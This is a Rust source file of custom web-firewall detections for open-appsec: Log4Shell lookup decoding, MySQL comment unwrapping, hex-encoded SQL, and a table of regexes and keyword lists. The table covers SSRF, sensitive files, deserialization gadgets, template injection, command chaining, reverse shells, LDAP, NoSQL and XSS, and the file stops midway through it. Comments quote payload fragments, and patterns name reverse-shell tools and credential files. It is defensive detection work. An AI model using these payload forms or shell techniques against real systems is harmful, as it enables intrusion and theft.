//! Detections of our own, added to what open-appsec's model finds. Each covers
//! a kind of attack the model is known to score too low, and each was measured
//! against recorded ordinary traffic before it was added: a detection that
//! raised false alarms there does not belong here.
//!
//! - Log4Shell (CVE-2021-44228) hidden behind Log4j's own lookup syntax:
//!   `${${lower:j}ndi:...}`, `${${::-j}${::-n}di:...}`, `${${env:X:-j}ndi:...}`.
//!   Log4j resolves those lookups before it acts, so they are resolved here the
//!   same way and the result is looked at.
//! - MySQL executable comments, `/*!50000select*/`: MySQL runs what is inside,
//!   so the markers are dropped and the value is scanned again.
//! - SQL constructs that ordinary text practically never contains: server
//!   variables, time-delay and file functions with their arguments, system
//!   catalogs, and a quote closed and followed by a comment.
//! - What the model has no signature for at all (`construct`, `name_construct`):
//!   addresses into the server's own network and the clouds' metadata services
//!   (SSRF), serialized objects and the classes attacks build them from,
//!   template expressions that reach an interpreter's internals, PHP code and
//!   stream wrappers, files nobody asks a site for, LDAP filters, query
//!   operators and prototype keys in the names of parameters, and headers
//!   added through a line break.
//! - Files asked for by name: a value that is a path to a server's logs, its
//!   system files or its users' dotfiles, configuration that holds secrets,
//!   and `../` written in look-alike or overlong characters.
//! - SQL the signatures miss: statements written in hex, `sp_password`,
//!   stored procedures called by name, server variables printed, quotes built
//!   from character codes, grants and new users, and always-true comparisons
//!   followed by a comment; LDAP filters that match every entry.
//! - What the test sets of other firewalls showed to be missed: commands for the
//!   mail server behind a form, a machine's administrative Windows shares,
//!   MongoDB's shell, scripts that time a query by keeping it busy, and
//!   functions called the long way round (`alert?.(1)`).

use crate::regex::Single;
use std::borrow::Cow;
use std::sync::LazyLock;

/// Lookups resolved before giving up: a real payload needs a handful.
const MAX_LOOKUPS: usize = 256;

/// Whether `value` asks Log4j to look something up over JNDI, once Log4j's
/// own lookups in it are resolved.
pub fn log4shell(value: &[u8]) -> bool {
    if !value.windows(2).any(|w| w == b"${") {
        return false;
    }
    let mut text = value.to_ascii_lowercase();
    for _ in 0..MAX_LOOKUPS {
        if text.windows(7).any(|w| w == b"${jndi:") {
            return true;
        }
        // the innermost lookup: a `${` with no `${` or `}` before its `}`
        let Some(open) = innermost(&text) else {
            return false;
        };
        let close = open + 2 + text[open + 2..].iter().position(|c| *c == b'}').expect("innermost has a close");
        let body = &text[open + 2..close];
        let value: Vec<u8> = if let Some(at) = body.windows(2).position(|w| w == b":-") {
            // `${anything:-default}`: unknown names resolve to their default
            body[at + 2..].to_vec()
        } else if let Some(rest) = body.strip_prefix(b"lower:").or_else(|| body.strip_prefix(b"upper:")) {
            rest.to_vec()
        } else if body.starts_with(b"jndi:") {
            return true;
        } else {
            // `${env:USER}` and the like: a value the attacker does not control
            b"x".to_vec()
        };
        text.splice(open..=close, value);
    }
    false
}

/// Start of the innermost `${...}`.
fn innermost(text: &[u8]) -> Option<usize> {
    let mut open = None;
    let mut i = 0;
    while i + 1 < text.len() {
        if text[i] == b'$' && text[i + 1] == b'{' {
            open = Some(i);
            i += 2;
            continue;
        }
        if text[i] == b'}' && open.is_some() {
            return open;
        }
        i += 1;
    }
    None
}

/// `/*!50000select*/` as MySQL reads it: the markers gone, the content kept.
/// `None` if there is no such comment.
pub fn unwrap_mysql_comments(value: &[u8]) -> Option<Vec<u8>> {
    static COMMENT: LazyLock<Single> = LazyLock::new(|| Single::new(r"/\*!\d{0,6}|\*/").expect("built-in expression compiles"));
    if !value.windows(3).any(|w| w == b"/*!") {
        return None;
    }
    // a space where the markers were, as the comment separated words
    Some(COMMENT.sub(value, b" "))
}

/// The longest run of white space the expressions below are shown.
const MAX_SPACES: usize = 32;

/// `value` with long runs of white space cut short. Where an expression may
/// skip white space in two places next to each other, or start at any of it, a
/// run of n takes it n * n steps: 64 KB of spaces held a worker for a second,
/// and a single expression cannot be stopped when the time for a request is up.
/// What an attack says does not depend on how many spaces it says it with.
fn short_spaces(value: &[u8]) -> Cow<'_, [u8]> {
    let space = |c: &u8| matches!(c, b' ' | b'\t'..=b'\r');
    let Some(first) = value.chunk_by(|a, b| space(a) && space(b)).position(|run| run.len() > MAX_SPACES) else {
        return Cow::Borrowed(value);
    };
    let mut out = Vec::with_capacity(value.len());
    for (at, run) in value.chunk_by(|a, b| space(a) && space(b)).enumerate() {
        if at < first || run.len() <= MAX_SPACES {
            out.extend_from_slice(run);
        } else {
            // both ends are kept, as a line break at either can be what matters
            out.extend_from_slice(&run[..MAX_SPACES / 2]);
            out.extend_from_slice(&run[run.len() - MAX_SPACES / 2..]);
        }
    }
    Cow::Owned(out)
}

/// The SQL construct in `value`, if it holds one of those ordinary text does not.
pub fn sql_construct(value: &[u8]) -> Option<&'static str> {
    // Cheap test first: every construct holds one of these characters
    if !value.iter().any(|c| matches!(c, b'@' | b'(' | b'.' | b'\'' | b'"' | b'#' | b'-')) {
        return None;
    }
    static CONSTRUCTS: LazyLock<Vec<(&'static str, Single)>> = LazyLock::new(|| {
        [
            // server variables: @@version, @@servername, @@datadir ...
            ("sql_server_variable", r"(?i)@@(?:version|servername|hostname|datadir|basedir|microsoftversion|language|spid)\b"),
            // time delays, with the arguments that make them one
            ("sql_time_delay", r"(?i)\b(?:pg_sleep|sleep)\s*\(\s*\d+(?:\.\d+)?\s*\)|\bbenchmark\s*\(\s*\d+\s*,|\bwaitfor\s+delay\s+'|\bdbms_pipe\s*\.\s*receive_message\s*\(|\brandomblob\s*\(\s*\d"),
            // reading files and settings of the server
            ("sql_server_access", r"(?i)\bload_file\s*\(|\bcurrent_setting\s*\(\s*'|\bxp_cmdshell\b|\binto\s+(?:out|dump)file\s+'"),
            // system catalogs
            ("sql_catalog", r"(?i)\binformation_schema\s*\.\s*(?:tables|columns|schemata)\b|\bsysibm\s*\.\s*sys\w+|\bpg_catalog\s*\.\s*pg_\w+|\bsys\s*\.\s*(?:objects|tables|columns|databases)\b"),
            // a value ended early by a quote, the rest of the statement commented away
            ("sql_quote_comment", r#"^[\w.@-]{0,64}['"]\s*(?:--|#)"#),
        ]
        .into_iter()
        .map(|(name, pattern)| (name, Single::new(pattern).expect("built-in expression compiles")))
        .collect()
    });
    let value = &*short_spaces(value);
    CONSTRUCTS.iter().find(|(_, re)| re.has_match(value)).map(|(name, _)| *name)
}

/// Whether `value` holds a SQL statement written as a hex number, as SQL
/// Server runs one through `EXEC(@s)` or MySQL compares one as text:
/// `0x730065006c0065006300740020...` is `select ` in UTF-16. Colours, hashes
/// and addresses decode to nothing that reads as SQL.
pub fn hex_statement(value: &[u8]) -> bool {
    const SQL: [&[u8]; 12] = [b"select ", b"union ", b"exec", b"declare ", b"waitfor ", b"insert ", b"drop ", b"@@", b"xp_", b"shutdown", b"cast(", b"sysobjects"];
    let mut rest = value;
    while let Some(at) = rest.windows(2).position(|w| w[0] == b'0' && (w[1] | 0x20) == b'x') {
        let digits = rest[at + 2..].iter().take_while(|c| c.is_ascii_hexdigit()).count();
        if digits >= 16 {
            let hex = &rest[at + 2..at + 2 + digits - digits % 2];
            let digit = |c: u8| (c as char).to_digit(16).unwrap_or(0) as u8;
            // UTF-16 text is ASCII with a zero after every byte: dropping the zeros reads both
            let text: Vec<u8> = hex.chunks(2).map(|pair| digit(pair[0]) << 4 | digit(pair[1])).filter(|&b| b != 0).map(|b| b.to_ascii_lowercase()).collect();
            // a statement is text; random bytes (a hash, an id) hold `@@` by chance
            let readable = text.iter().all(|&b| b.is_ascii_graphic() || b == b' ');
            if readable && SQL.iter().any(|word| text.windows(word.len()).any(|w| w == *word)) {
                return true;
            }
        }
        rest = &rest[at + 2 + digits..];
    }
    false
}

/// Detections of a file a request asks for. They hold in a parameter, a header,
/// a cookie or a body, not in the address itself: a site's own paths are its
/// own (`/etc/clientlibs/` is where Adobe Experience Manager keeps its files).
pub const ONLY_IN_PARAMETERS: [&str; 4] = ["log_file", "system_path", "home_dotfile", "secret_config"];

/// A detection of our own: its name, as logs and `disabled_indicators` have
/// it, the kind of attack, and a score. From 6 a request is refused at every
/// sensitivity; one at 5 is likely and not certain, and is let be at `low`.
pub type Construct = (&'static str, &'static str, f64);

/// What a value holds that the model has no signature for, and ordinary text
/// practically never contains: addresses that lead back into the server's own
/// network, serialized objects, template expressions, and the like. The
/// commonest reason for each to be written into a request is to attack with it.
///
/// Anchored where it can be: a value that *is* an address to the loopback
/// interface asks the server to fetch it, a sentence that mentions one does not.
pub fn construct(value: &[u8]) -> Option<Construct> {
    if value.len() < 4 {
        return None;
    }
    const SSRF: &str = "Server Side Request Forgery";
    const RCE: &str = "Remote Code Execution";
    const OBJECT: &str = "Insecure Deserialization";
    const FILES: &str = "Path Traversal";
    const SQL: &str = "SQL Injection";
    const LDAP: &str = "LDAP Injection";
    // Each expression with what a value must hold, in any case, for it to
    // match at all. One pass over the value finds which of them are worth
    // running, and for ordinary values that is none.
    struct Table {
        constructs: Vec<(Construct, Single)>,
        literals: aho_corasick::AhoCorasick,
        /// For each literal, the constructs it calls for, a bit each.
        calls_for: Vec<u64>,
    }
    static TABLE: LazyLock<Table> = LazyLock::new(|| {
        let table: [(Construct, &[&str], &str); 56] = [
            // -- addresses a server must not be made to fetch
            // the metadata services of the clouds, however the address is written around them
            (("ssrf_cloud_metadata", SSRF, 9.0), &["169.254.", "100.100.100.200", "metadata.google", "fd00:ec2", "a9fe:a9fe", "/meta-data", "/computemetadata", "kubernetes.default", "metadata.packet"], r"(?i)\b169\.254\.169\.254\b|\b169\.254\.170\.2\b|\b100\.100\.100\.200\b|\bmetadata\.google\.internal\b|\bfd00:ec2::254\b|::ffff:a9fe:a9fe|/latest/meta-data\b|/computeMetadata/v1\b|\bkubernetes\.default\.svc\b|\bmetadata\.packet\.net\b"),
            // schemes no link is written with
            (("ssrf_scheme", SSRF, 8.0), &["://"], r"(?i)^\s*(?:gopher|dict|tftp|ldaps?|sftp|netdoc|jar|file|local_file)://|^\s*jar:https?://"),
            // a host written as one number, in hex or in octal: only to get past a filter
            (("ssrf_obscured_host", SSRF, 8.0), &["://", "http:"], r"(?i)^\s*(?:https?|ftp):/{0,2}(?:0x[0-9a-f]+(?:\.(?:0x)?[0-9a-f]+){0,3}|0[0-7]+(?:\.\d+){0,3}|\d{8,10}|0|\[::ffff:[0-9a-f.:]+\])(?:[:/?#]|$)"),
            // the server itself and its private neighbours, when that is all the value is
            (("ssrf_internal_address", SSRF, 5.0), &["://"], r"(?i)^\s*(?:https?|ftp)://(?:localhost|127\.\d+(?:\.\d+){0,2}|0\.0\.0\.0|\[::1?\]|10\.\d+\.\d+\.\d+|192\.168\.\d+\.\d+|172\.(?:1[6-9]|2\d|3[01])\.\d+\.\d+)(?::\d+)?(?:[/?#]\S*)?\s*$"),
            // -- files read through a wrapper, and files nobody asks a site for
            (("stream_wrapper", FILES, 8.0), &["://"], r"(?i)^\s*(?:php|expect|phar|zip|glob|data|ogg|rar|ssh2|compress\.(?:zlib|bzip2))://"),
            // Tomcat drops `;...` from a segment, and what is in front of it never sees `..`
            (("path_parameter_traversal", FILES, 7.0), &["..;"], r"(?:^|/)\.\.;[^/]*/"),
            (("sensitive_file", FILES, 7.0), &[".git/", ".env", ".ssh/", ".aws/", ".htpasswd", "web-inf/", "wp-config", "etc/", "proc/self"], r"(?i)(?:^|/)(?:\.git/(?:config|HEAD|index)|\.env(?:\.[\w-]+)?|\.ssh/(?:id_[a-z0-9]+|authorized_keys)|\.aws/credentials|\.htpasswd|WEB-INF/web\.xml|wp-config\.php)(?:[?#\x00]|$)|^/?(?:etc/(?:shadow|passwd|sudoers)|proc/self/(?:environ|cmdline|maps))(?:[?#\x00]|$)"),
            // a value that is a path into a server's logs, its system or its users' homes,
            // whole: a sentence that mentions /etc/hosts asks for nothing
            (("log_file", FILES, 7.0), &["log", "messages"], r"(?i)^\s*(?:[a-z]:)?[\\/]?(?:[\w .~-]+[\\/])*?logs?[\\/](?:[\w.-]+[\\/])*(?:[\w.-]*(?:access|error|ftp|auth|mail|system|catalina|httpd|apache|nginx|php)[\w.-]*(?:\.log|_log|\.txt|\.out)|messages|syslog|xferlog|secure|maillog)(?:\.\d+)?\s*$"),
            (("system_path", FILES, 7.0), &["proc/", "etc/", "boot/", "root/", "windows", "winnt", "system32", "inetpub", "program files", "xampp", "lampp", "appserv", "wamp"], r"(?i)^\s*/(?:proc/(?:self|\d+|net|version|cpuinfo|meminfo|mounts|cmdline|environ|sched_debug)\b|etc/(?:passwd|shadow|group|gshadow|hosts|hostname|issue|crontab|fstab|mtab|resolv\.conf|sudoers|master\.passwd|ssh/[\w.-]+|ssl/[\w./-]+|mysql/[\w./-]+|apache2?/[\w./-]+|httpd/[\w./-]+|nginx/[\w./-]+|php[\d.]*/[\w./-]+|krb5\.keytab|init\.d/[\w.-]+|rc\.local|environment|network/interfaces|sysconfig/[\w./-]+)\s*$|boot/[\w./-]+|root/)|^\s*(?:[a-z]:[\\/]*|[\\/]+)(?:windows|winnt)(?:[\\/]+system32)?[\\/]*$|(?:windows|winnt)[\\/]+(?:win\.ini|system\.ini|repair[\\/]|panther[\\/]|debug[\\/]netsetup|system32[\\/]+(?:config[\\/]|drivers[\\/]+etc\b|inetsrv\b))|^\s*[a-z]:[\\/]*(?:boot\.ini|inetpub|program files[\\/]+(?:apache|xampp|mysql)|xampp|wamp|appserv|apache|php|mysql)\b|^\s*/opt/(?:lampp|xampp)/"),
            (("home_dotfile", FILES, 7.0), &[".bash", ".zsh", ".profile", ".netrc", ".cshrc", ".login", "_history", ".pgpass", ".my.cnf", ".viminfo", ".rhosts", ".htaccess", ".htpasswd", ".git-credentials", ".npmrc", ".pypirc", ".kube/", ".docker/"], r"(?i)(?:^\s*|[\\/])\.(?:bash_(?:history|profile|logout)|bashrc|zshrc|zsh_history|profile|netrc|cshrc|tcshrc|login|mysql_history|psql_history|python_history|pgpass|my\.cnf|viminfo|rhosts|htaccess|htpasswd|git-credentials|npmrc|pypirc|kube/config|docker/config\.json)\s*$"),
            // the configuration that holds an application's or a server's secrets
            (("secret_config", FILES, 6.0), &["web.config", "global.asa", "config.inc", "configuration.php", "localsettings", "config.asp", "_config.php", "database.yml", "secrets.yml", "appsettings", "metabase.xml", "php.ini", "my.ini", "my.cnf", "httpd.conf", "nginx.conf", "grub.conf", "tomcat-users"], r"(?i)(?:^\s*|[\\/])(?:web\.config|global\.asa|config\.inc\.php|configuration\.php|localsettings\.php|config\.asp|_config\.php|database\.yml|secrets\.yml|appsettings(?:\.\w+)?\.json|metabase\.xml|php\.ini|my\.ini|my\.cnf|httpd\.conf|nginx\.conf|grub\.conf|tomcat-users\.xml)\s*$"),
            // `../` written with look-alike or overlong characters, which some servers
            // normalize into the real ones after the filters have looked
            (("encoded_traversal", FILES, 7.0), &["\u{2025}", "\u{2024}", "\u{ff0e}", "\u{fe68}", "\u{ff0f}", "\u{ff3c}", "%c0", "%c1", "%e0", "%u", "0x2e"], concat!(
                r"(?i)(?:‥|(?:․|．|%c0%ae|%e0%80%ae|%c0%2e|%uff0e|%u002e|0x2e)(?:\.|%2e|․|．|%c0%ae|%e0%80%ae|%c0%2e|%uff0e|%u002e|0x2e)|(?:\.|%2e)(?:․|．|%c0%ae|%e0%80%ae|%c0%2e|%uff0e|%u002e|0x2e))",
                r"(?:/|\\|%2f|%5c|0x2f|0x5c|﹨|／|＼|%c0%af|%c1%9c|%c1%1c|%c0%5c|%e0%80%af|%u2215|%u2216|%uff0f)",
                r"|(?:\.|%2e)(?:\.|%2e)(?:﹨|／|＼|%c0%af|%c1%9c|%c1%1c|%c0%5c|%e0%80%af|%u2215|%u2216|%uff0f|0x2f|0x5c)",
            )),
            // -- objects for a deserializer
            // Java, .NET and Python streams begin the same way every time, in base64 too
            (("serialized_object", OBJECT, 9.0), &["ro0ab", "aced0005", "aaeaaad", "gasv"], r"^\s*(?:rO0AB[A-Za-z0-9+/]{16}|(?i:aced0005[0-9a-f]{16})|AAEAAAD/////[A-Za-z0-9+/]{8}|gASV[A-Za-z0-9+/]{16})"),
            (("serialized_php_object", OBJECT, 8.0), &["0:\"", "1:\"", "2:\"", "3:\"", "4:\"", "5:\"", "6:\"", "7:\"", "8:\"", "9:\""], r#"(?:^|[;{}])[OC]:\d{1,5}:"[A-Za-z_\\][\w\\]*":\d+:\{"#),
            (("yaml_object_tag", OBJECT, 9.0), &["!!", "!ruby/", "os\n", "posix\n", "nt\n", "subprocess\n", "builtins\n", "__builtin__\n"], r"!!python/(?:object|name|module)|!!javax?\.[\w.]+|!ruby/(?:object|hash|struct|class):|^c(?:os|posix|nt|subprocess|builtins|__builtin__)\n\w+\n"),
            // the classes deserialization attacks are built from
            (("gadget_class", OBJECT, 9.0), &["rowset", "templatesimpl", "org.apache.commons", "java.lang.", "javax.script", "urlclassloader", "objectdataprovider", "system.diagnostics", "system.configuration", "org.springframework", "org.codehaus", "bsh.interpreter"], r"com\.sun\.rowset\.JdbcRowSetImpl|(?:com\.sun\.)?org\.apache\.xalan\.(?:internal\.)?xsltc\.trax\.TemplatesImpl|org\.apache\.commons\.(?:collections\d?\.functors|beanutils\.BeanComparator)|java\.lang\.(?:Runtime|ProcessBuilder)\b|javax\.script\.ScriptEngineManager|java\.net\.URLClassLoader|System\.Windows\.Data\.ObjectDataProvider|System\.Diagnostics\.Process\b|System\.Configuration\.Install\.AssemblyInstaller|org\.springframework\.context\.support\.(?:ClassPathXml|FileSystemXml)ApplicationContext|org\.codehaus\.groovy\.runtime\.|bsh\.Interpreter"),
            // -- expressions for a template engine
            // the way into Python's and Node's internals from inside a template
            (("template_internals", RCE, 9.0), &["__class__", "__mro__", "__subclasses__", "__globals__", "__builtins__", "__import__", "__base__", "__bases__", "mainmodule", "child_process", "_self.env", "freemarker", "getruntime", "@java", "t(java", "t(org", "t( ", "constructor.constructor"], r#"__(?:class|mro|subclasses|globals|builtins|import|bases?)__\s*[.\[()]|process\.mainModule\b|require\(\s*['"]child_process['"]\s*\)|_self\.env\.|freemarker\.template\.utility\.|getRuntime\(\)\s*\.\s*exec\s*\(|@java\.lang\.\w+@|\bT\(\s*(?:java|javax|org)\.[\w.]+\s*\)|constructor\.constructor\s*\("#),
            (("template_code", RCE, 8.0), &["{php}", "<%", "%{", "${", "#{", "<#assign", "#set", "$class"], r"(?i)\{php\}|<%=?\s*(?:system|exec|eval|spawn|`|%x|io\.popen|kernel\.|file\.(?:read|open)|open3|__send__|require\s)|#\{\s*(?:`|%x\(|(?:system|exec|spawn)\s*\(|kernel\.|io\.popen|file\.read|__send__)|(?:[#$]\{|<%=?)\s*(?:global\.|root\.)?process\.(?:env|binding|kill|exit|execPath|execArgv|ppid|pid|getuid|dlopen|chdir|umask|argv)\b|(?:%|\$)\{\s*\(?\s*#[\w.]+\s*=|<#assign\s+\w+\s*=|#set\s*\(\s*\$\w+\s*=|\$class\.inspect\s*\(|<%=?\s*(?:global\.)?process(?:\.\w+)?\s*%>"),
            // the multiplication every scanner tries first
            (("template_probe", RCE, 6.0), &["{{", "${", "#{", "*{", "<%="], r"(?:\{\{|\$\{|#\{|\*\{|<%=)\s*\d{1,5}\s*\*\s*'?\d{1,5}'?\s*(?:\}\}|\}|%>)"),
            // -- code written where text is expected
            (("php_code", RCE, 9.0), &["<?", "eval", "assert"], r"(?is)<\?(?:php\b|=).{0,200}?(?:\b(?:system|exec|eval|passthru|shell_exec|assert|popen|base64_decode|phpinfo)\s*\(|\$_(?:GET|POST|REQUEST|COOKIE|SERVER)\b|`)|\b(?:eval|assert)\s*\(\s*(?:base64_decode|gzinflate|str_rot13)\s*\("),
            (("server_side_include", RCE, 8.0), &["<!--", "<esi:"], r"(?i)<!--\s*#\s*(?:exec|include|echo|printenv)\b|<esi:(?:include|inline|eval|vars)\b"),
            (("class_loader", RCE, 9.0), &["classloader"], r"(?i)\bclass\s*(?:\.|\[\s*['\x22]?)\s*module\s*(?:\.|['\x22]?\s*\]\s*\[\s*['\x22]?)\s*classLoader\b"),
            // an attribute closed and an event handler written after it, at the
            // start of the value: `" onerror=`. Markup a page reports about
            // itself has handlers inside its tags.
            (("event_handler", "Cross Site Scripting", 7.0), &["onerror", "onload", "onclick", "ondblclick", "onauxclick", "oncontextmenu", "onmouse", "onpointer", "ontouch", "onkey", "onfocus", "onblur", "onwheel", "ontoggle", "onanimation", "ontransition", "onbegin", "onend", "onstart", "onshow", "onchange", "oninput", "onsubmit", "ondrag", "ondrop", "onscroll", "onresize", "onselect", "onpage", "onhashchange", "onpopstate", "onmessage", "oncopy", "onpaste", "oncut", "onplay", "onunload", "onbeforeunload", "onreadystatechange", "onsearch", "oninvalid", "onprogress"], r#"(?i)^[^<>]{0,30}?["'/]\s*on(?:error|load|click|dblclick|auxclick|contextmenu|mouse\w+|pointer\w+|touch\w+|key\w+|focus\w*|blur|wheel|toggle|animation\w+|transition\w+|begin|end|start|show|change|input|submit|drag\w*|drop|scroll|resize|select|page\w+|hashchange|popstate|message|copy|paste|cut|play|unload|beforeunload|readystatechange|search|invalid|loadstart|progress)\s*="#),
            // a command chained after what the field was meant to hold, at its start:
            // `x; id`, `| whoami`, `127.0.0.1 && cat /etc/passwd`
            (("os_command_chain", RCE, 8.0), &["whoami", "id", "uname", "/etc/", "wget", "curl", "nc", "bash", "sh", "powershell", "certutil", "wmic", "ps", "ping", "nslookup", "sleep", "timeout", "cmd", "net", "systeminfo", "ifconfig", "ipconfig", "ls", "dir", "pwd", "mount", "hostname", "tasklist", "env", "schtasks", "dig"], r#"(?i)^\s*[\w.'"@:/-]{0,40}\s*(?:;|\|\|?|&&?|\n|`|\$\()\s*(?:(?:whoami|id|uname|systeminfo|ifconfig|ipconfig|net\s+user|pwd|mount|hostname|tasklist|printenv|env)(?:\s+-a)?\s*(?:$|[;|&`)#>])|(?:cat\s+/etc/\w+|(?:wget|curl)\s+\S+|ncat?\s+\S+|(?:ba)?sh\s+-[ic]|powershell|certutil|wmic|ps\s+-?(?:ef|aux)|ping\s+-[cn]\s*\d+|(?:nslookup|dig)\s+\S+|sleep\s+\d+|timeout\s+(?:/t\s+)?\d+|schtasks\s+/\w+|cmd(?:\.exe)?\s+/[ck]|ls\s+-la?|dir\s+[a-z]:)(?:\s|$|[;|&`)]))"#),
            // a shell handed to the network, or a payload fetched and run
            (("reverse_shell", RCE, 9.0), &["/dev/tcp", "/dev/udp", "nc ", "ncat", "nc.exe", "bash -i", "socat", "powershell", "certutil", "mshta", "regsvr32", "bitsadmin"], r"(?i)/dev/(?:tcp|udp)/[\w.-]+/\d+|\bnc(?:at)?(?:\.exe)?\s+(?:[\w.-]+\s+\d+\s+)?-\w*e\s+\S*(?:sh|bash|cmd(?:\.exe)?)\b|\bbash\s+-i\s+>&|\bsocat\b.{0,60}\bexec:|\bpowershell(?:\.exe)?\b.{0,80}(?:\biex\b|invoke-expression|downloadstring|\s-enc(?:odedcommand)?\s)|\bcertutil(?:\.exe)?\s+-urlcache\b|\bmshta(?:\.exe)?\s+(?:https?:|javascript:|vbscript:)|\bregsvr32\b.{0,40}/i:https?:|\bbitsadmin\b.{0,20}/transfer\b"),
            // a MongoDB query where a value was expected, written out as JSON
            (("nosql_operator", "NoSQL Injection", 5.0), &["\"$", "'$", "$or", "$and", "$nor", "$where", "$ne", "$gt", "$lt", "$regex", "$nin", "$exists", "$expr"], r#"\{\s*["']\$(?:ne|gt|gte|lt|lte|regex|nin|in|exists|not|or|and|nor|where|expr|function)["']\s*:|(?:^|[\s,{(])\$(?:or|and|nor|where|ne|gt|gte|lt|lte|regex|nin|exists|expr)\s*:\s*[\[{'"\w]"#),
            // -- SQL the model has no signature for
            // `sp_password` anywhere in a statement keeps SQL Server from logging it
            (("sql_log_evasion", SQL, 7.0), &["sp_password"], r"(?i)\bsp_password\b"),
            (("sql_procedure_call", SQL, 7.0), &["exec"], r"(?i)\bexec(?:ute)?\s*\(?\s*(?:master\s*\.\s*(?:dbo)?\s*\.\s*)?(?:xp|sp)_[a-z]{3,}"),
            (("sql_variable_output", SQL, 7.0), &["@@"], r"(?i)\b(?:print|select)\s+@@[a-z_]+|(?:^|[\s(,+=])@@(?:version(?:_comment|_compile_os)?|servername|servicename|spid|language|langid|identity|rowcount|error|trancount|dbts|connections|microsoftversion|nestlevel|procid|remserver|datadir|basedir|hostname|port|socket|secure_file_priv|plugin_dir|tmpdir|global\.\w+|session\.\w+)(?![\w@/])"),
            // a quote or a wildcard built from its character code, to get past escaping
            (("sql_quote_from_code", SQL, 7.0), &["char", "chr"], r"(?i)\b(?:n?char|chr)\s*\(\s*(?:39|34|37|0x2[257])\s*\)"),
            (("sql_privilege", SQL, 7.0), &["grant", "identified"], r"(?i)\bgrant\s+(?:connect|resource|dba)\b(?:\s*,\s*\w+)*\s+to\s+\w|\bgrant\s+all\s+privileges\s+on\b|\bcreate\s+user\s+\S+\s+identified\s+by\b"),
            // a comparison that is always true, at the end of what the query was given
            (("sql_tautology", SQL, 6.0), &["or", "and"], r#"(?i)\b(?:or|and)\s+(?:(['"]?)(\w{1,20})\1\s*=\s*\1\2\1|true|not\s+false)\s*(?:--|#|/\*|;)"#),
            // a column compared with a hex literal, as blind injection reads data a byte at a time
            (("sql_hex_comparison", SQL, 6.0), &["0x"], r"(?i)\b(?:or|and)\s+\w{1,30}\s*(?:[<>]=?|<>|!?=)\s*0x[0-9a-f]{2,}\b"),
            // a filter closed and another opened: `*)(uid=*`, `)(|(a=b`
            (("ldap_filter", LDAP, 6.0), &[")(", "(&", "(|"], r"\*\)\(\s*[\w|&!]|\)\(\s*[|&!]\s*\(|\)\(\s*&?\s*\(?\w+=\*\)|^\s*\(\s*[&|]\s*\(\s*[\w-]+\s*[~<>]?=[^)]*\)\s*\("),
            // an LDAP filter that matches every entry
            (("ldap_true_filter", LDAP, 6.0), &[")(", "=*"], r"(?i)\)\s*\(\s*[&|]\s*\)|\(\s*(?:objectclass|cn|uid|mail|samaccountname|userpassword|sn|givenname|member)\s*=\s*\*\s*\)"),
            // -- seen missed in GoTestWAF, OWASP CRS's tests and SecLists
            // the shell of MongoDB called by name, and JavaScript that keeps a query busy to time it
            (("nosql_script", "NoSQL Injection", 5.0), &["db."], r"(?:^|[;'\x22}/\s])db\.[\w$]{1,60}\.(?:insert|insertOne|insertMany|remove|drop|deleteOne|deleteMany|update|updateOne|updateMany|find|findOne|aggregate|mapReduce|save)\s*\(\s*[{\[)]"),
            (("script_delay_loop", RCE, 7.0), &["while"], r"(?is)\bdo\s*\{[^}]{0,120}\bnew\s+date\b[^}]{0,60}\}\s*while\s*\(|^\s*while\s*\(\s*(?:true|1|!null|new\s+date(?:\(\))?|\+?infinity)\s*\)\s*(?:;|\{\s*\})?\s*$"),
            // a line break, then a command for the mail server behind a contact form. Only
            // near the start: somebody may paste a mail server's log into a long message.
            (("mail_command", "Mail Injection", 7.0), &["rcpt", "mail from", "ehlo", "helo", "quit", "auth ", "capability", "fetch", "search", "top "], r"^[^\r\n]{0,80}[\r\n]+\s*(?:(?i:rcpt\s+to\s*:|mail\s+from\s*:\s*<?\S+@|(?:ehlo|helo)\s+[\w-]+(?:\.[\w-]+)+\s*(?:[\r\n]|$))|AUTH\s+(?:PLAIN|LOGIN|CRAM-MD5|\w+\s+[A-Za-z0-9+/]{12,}={0,2}\s*$)|TOP\s+\d+\s+\d+\s*$|[A-Z]\d{1,5}\s+(?:CAPABILITY|FETCH|LOGIN|EXAMINE|SEARCH|LOGOUT)\b)|^/?[\r\n]+\s*(?i:quit)\s*$"),
            // the administrative shares of a Windows machine; an ordinary share is somebody's document
            (("windows_admin_share", FILES, 7.0), &["$\\", "$/", "admin$", "ipc$", "ntuser.dat"], r"(?i)^\s*(?:\\\\|//)[^\\/\s]{1,100}[\\/](?:[a-z]|admin|ipc)\$(?:[\\/]|\s*$)|[\\/]ntuser\.dat\s*$"),
            (("os_command_chain", RCE, 8.0), &["getent", "set /a", "regedit", "reg query", "reg add", "reg save", "iwmi", "invoke-"], r"(?i)^[^\r\n;|&]{0,80}(?:;|\|\|?|&&?|\n|`|\$\()\s*(?:getent\s+(?:hosts|passwd|group|shadow)\b|set\s+/a\s+\S|regedit(?:\.exe)?\s+/[a-z]\b|reg(?:\.exe)?\s+(?:query|add|save)\s+\S|iwmi\s+-|invoke-(?:expression|webrequest|restmethod|wmimethod|command)\b)"),
            (("windows_batch_loop", RCE, 6.0), &["for /"], r"(?i)\bfor\s+/[dflr]\b.{0,120}%{1,2}[a-z]\s+in\s*\(.{0,200}\)\s*do\b"),
            (("fork_bomb", RCE, 8.0), &["(){", "() {"], r":\s*\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}"),
            // Perl code inside a string, and Node's own module loader
            (("perl_interpolation", RCE, 8.0), &["@{"], r"(?i)@\{\s*\[\s*(?:system|exec|qx|open|eval|keys\s+%env|&\s*core::)"),
            (("node_internals", RCE, 8.0), &["require.main", "_load(", "$$nd_func$$"], r"(?i)\brequire\.main\.constructor\b|\bconstructor\._load\s*\(|_\$\$nd_func\$\$_"),
            // a dialog or `eval` called the long way round, to get past a filter on `alert(`
            (("script_indirect_call", "Cross Site Scripting", 7.0), &["alert", "prompt", "confirm", "eval"], r"(?i)\b(?:alert|prompt|confirm|eval)\s*(?:\?\.\s*\(|\.\s*(?:call|apply)\s*\()|\beval\s*\(\s*atob\s*\("),
            // `<` and `>` as the characters that become them in another character set
            (("script_disguised_tag", "Cross Site Scripting", 7.0), &["%u00ab", "%u00bc", "«", "¼"], r"(?is)(?:%u00ab|%u00bc|«|¼)\s*script\b.{1,300}?(?:%u00ab|%u00bc|«|¼)\s*/\s*script\b"),
            (("xml_include", "XML External Entity", 7.0), &["xinclude", "xi:include"], r"(?i)<\s*xi:include\b|xmlns:\w+\s*=\s*['\x22]https?://www\.w3\.org/2001/xinclude['\x22]"),
            // more ways to write an address that only a server follows
